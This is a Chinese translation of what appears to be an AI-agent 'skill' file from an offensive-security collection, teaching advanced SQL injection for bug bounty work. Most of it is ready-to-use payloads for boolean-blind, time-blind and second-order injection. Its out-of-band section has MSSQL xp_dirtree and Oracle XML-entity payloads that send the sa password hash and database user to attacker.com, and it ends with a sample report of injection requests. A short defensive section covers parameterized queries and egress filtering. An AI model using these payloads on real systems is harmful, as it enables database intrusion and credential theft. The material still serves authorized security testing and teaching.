---
name: advanced-sql-injection-sqli
title: 高级 SQL 注入（SQLi）
description: 执行高级 SQL 注入攻击，绕过 WAF 并从复杂架构中提取数据。使用本技能应对 MySQL、PostgreSQL、MSSQL 与 Oracle 上的布尔盲注、时间盲注、二次注入与带外（OOB）SQL 注入。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [sqli, sql-injection, blind-sqli, oob-sqli, second-order-sqli, waf-bypass, owasp-top-10]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/advanced-sql-injection-sqli/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 高级 SQL 注入（SQLi）

## 使用场景
- 当基础的报错型或 UNION 型 SQL Payload（`' OR 1=1--`）被过滤，或无法返回可见结果时。
- 在攻击现代框架时，数据现在被存储，但稍后会在另一个查询中执行（二次注入 SQLi）。
- 通过带外（OOB）技术经 DNS 从防火墙严密的网络环境中外带数据。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：布尔盲注 SQLi

```sql
-- 概念：应用程序不返回任何数据库错误，也不返回任何查询数据。
-- 但是，它会根据末尾的 SQL 条件为 TRUE 还是 FALSE，
-- 返回略有不同的 HTTP 响应（例如 "User exists" 与 "User does not exist"）。

-- 1. 识别差异：
-- True Payload: `id=1' AND 1=1--` -> Returns HTTP 200 OK (Content length 500)
-- False Payload: `id=1' AND 1=0--` -> Returns HTTP 404 (Content length 200)

-- 2. 逐字符提取数据（二分查找 / 模糊测试）：
-- “数据库名的第一个字母是 'a' 吗？”
id=1' AND SUBSTRING(database(),1,1)='a'--

-- 使用 ASCII 转换，便于脚本化大于/小于判断：
-- “第一个字母的 ASCII 值是否 > 100？”
id=1' AND ASCII(SUBSTRING(database(),1,1)) > 100--
-- 如果页面正常加载（HTTP 200），答案为 YES。如果返回 404，答案为 NO。
```

### 阶段 2：时间盲注 SQLi

```sql
-- 概念：应用程序完全盲。无论条件为 True 还是 False，
-- 它总是返回完全相同的 HTML。我们强制数据库在条件为 True 时暂停执行。

-- 1. PostgreSQL 时间延迟 Payload：
id=1'; SELECT pg_sleep(10)--
-- 如果服务器恰好用 10 秒才响应，则存在 SQL 注入漏洞。

-- 2. 通过时间提取数据（MySQL 示例）：
-- “如果数据库名的第一个字母是 'A'，睡眠 5 秒。否则，立即返回。”
id=1' AND IF(ASCII(SUBSTRING(database(),1,1))=65, SLEEP(5), 0)--

-- 警告：基于时间的 SQLi 极其缓慢，如果 sleep 命令在高流量页面上堆积，
-- 可能导致拒绝服务（DoS）。请谨慎使用。
```

### 阶段 3：通过 DNS 的带外（OOB）SQLi

```sql
-- 概念：应用程序是盲的且异步的（时间延迟无效或不可靠）。
-- 我们强制数据库服务器本身向攻击者控制的服务器发起 DNS 请求，
-- 将窃取的数据直接放入 DNS 查询的子域中。

-- 前置条件：获取一个 Burp Collaborator payload，或使用 interactions.sh（例如 `attacker.com`）。

-- 1. MSSQL（使用 xp_dirtree 或 master..xp_fileexist 发起 SMB/DNS 请求）：
-- 我们将 DBA 密码哈希拼接到 URL 中。
EXEC master..xp_dirtree '\\' + (SELECT master.dbo.fn_varbintohexstr(password_hash) FROM sys.sql_logins WHERE name='sa') + '.attacker.com\a'

-- 2. Oracle（使用 UTL_HTTP 或 UTL_INADDR）：
SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT user FROM dual)||'.attacker.com/"> %remote;]>'),'/l') FROM dual;

-- 攻击者检查其 DNS 日志，会看到如下查询：
-- `0x01004086CEB611.attacker.com`。前缀就是窃取的 SQL Server 密码哈希。
```

### 阶段 4：二次注入 SQLi

```sql
-- 概念：应用程序在向数据库写入时安全地净化了输入（例如转义引号）。
-- 但是，当应用程序稍后从数据库中读取该数据以构建新查询时，它盲目地信任了这些数据。

-- 1. 注入（注册页面 —— 参数化/转义正确）：
-- 用户名：`admin'--`
-- 后端注册了该用户。数据库安全地保存了字面字符串：`admin'--`

-- 2. 执行（密码重置页面 —— 存在漏洞）：
-- 用户为自己的账户（`admin'--`）发起密码重置。
-- 后端假定数据库数据是安全的，构建了查询：
-- `UPDATE users SET password='NewPassword' WHERE username='admin'--'`
-- 末尾的 `--` 注释掉了任何安全检查（例如 `AND tenant_id=5`），结果攻击者更改了真正的 `admin` 的密码。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Injection Vector] --> B{Does app return DB errors?}
    B -->|Yes| C[Use Error-Based SQLi (e.g., `EXTRACTVALUE`)]
    B -->|No| D{Does app return data from the query?}
    D -->|Yes| E[Use UNION-Based SQLi]
    D -->|No| F{Does HTTP response change on True/False?}
    F -->|Yes| G[Use Boolean-Based Blind SQLi]
    F -->|No| H{Is the server heavily firewalled preventing Outbound?}
    H -->|Yes| I[Use Time-Based Blind SQLi `SLEEP()`]
    H -->|No| J[Use OOB DNS Exfiltration for speed]
```


## 🔵 蓝队检测与防御
- **参数化查询（预编译语句）**：彻底根除 SQL 注入的手段。绝不要将用户输入拼接到 SQL 语法字符串中。使用参数化查询（例如 Java 中的 `PreparedStatement`、PHP 中的 PDO），让数据库驱动严格将变量强制转换为字符串或整数，使其永远不会被解析为可执行的 SQL 命令。
- **严格使用 ORM**：对象关系映射器（Hibernate、EntityFramework、Prisma）天然可以防止大多数 SQL 注入。但是，必须审计开发者，确保他们没有绕过 ORM，用手工拼接的字符串执行原始查询（`.RawQuery()`）。
- **出口过滤**：为缓解带外（OOB）SQLi，应阻断数据库服务器子网的所有出站 DNS 与 HTTP 请求。永远不应允许数据库服务器解析外部互联网域名。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 盲注 SQLi | 数据库不向网页输出数据的攻击方式。攻击者必须通过提出 True/False 问题（布尔）或观察服务器响应时间（时间盲注）来重建数据库 |
| WAF 规避 | 使用特定编码、替代 SQL 语法（例如用 `/**/` 替换空格）或 HTTP 参数污染来绕过 Web 应用防火墙 |
| SQLmap | 一个开源渗透测试工具，可自动化检测与利用 SQL 注入缺陷并接管数据库服务器 |

## 输出格式
```
漏洞赏金报告：时间盲注 SQLi 导致数据库导出
=============================================================
漏洞：盲注 SQL 注入（OWASP A03:2021）
严重程度：严重（CVSS 9.8）
目标：`https://api.company.com/v1/user/search`

描述：
该搜索端点通过 `sort_by` 参数存在时间盲注 SQL 注入漏洞。标准的 UNION 与报错型 Payload 返回了通用 500 错误，确认了异常的存在，而注入则通过强制 PostgreSQL 引擎执行 `pg_sleep()` 命令得到确认。

通过使用将字符 ASCII 值映射到睡眠条件的二分查找算法，攻击者可以提取数据库框架内的每一张表、每一列和每一行数据，而不会在前端触发任何可见的错误或异常。

复现步骤：
1. 发送标准 HTTP GET 请求：
   `GET /v1/user/search?sort_by=name`（响应：100ms）
2. 注入 5 秒睡眠 Payload：
   `GET /v1/user/search?sort_by=name';SELECT pg_sleep(5)--`
3. 观察服务器响应时间与注入的延迟精确吻合（响应：5120ms）。
4. 提取映射为 '5' 的数据库用户名的第一个字符：
   `GET /v1/user/search?sort_by=name';SELECT CASE WHEN (ASCII(SUBSTRING(user,1,1))=53) THEN pg_sleep(5) ELSE pg_sleep(0) END--`

影响：
数据机密性完全沦陷。应用程序的整个底层数据库，包括哈希后的凭据与 PII，都可被未认证攻击者测绘并提取。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- OWASP：[Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- PayloadsAllTheThings：[SQL Injection Methods](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/advanced-sql-injection-sqli/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
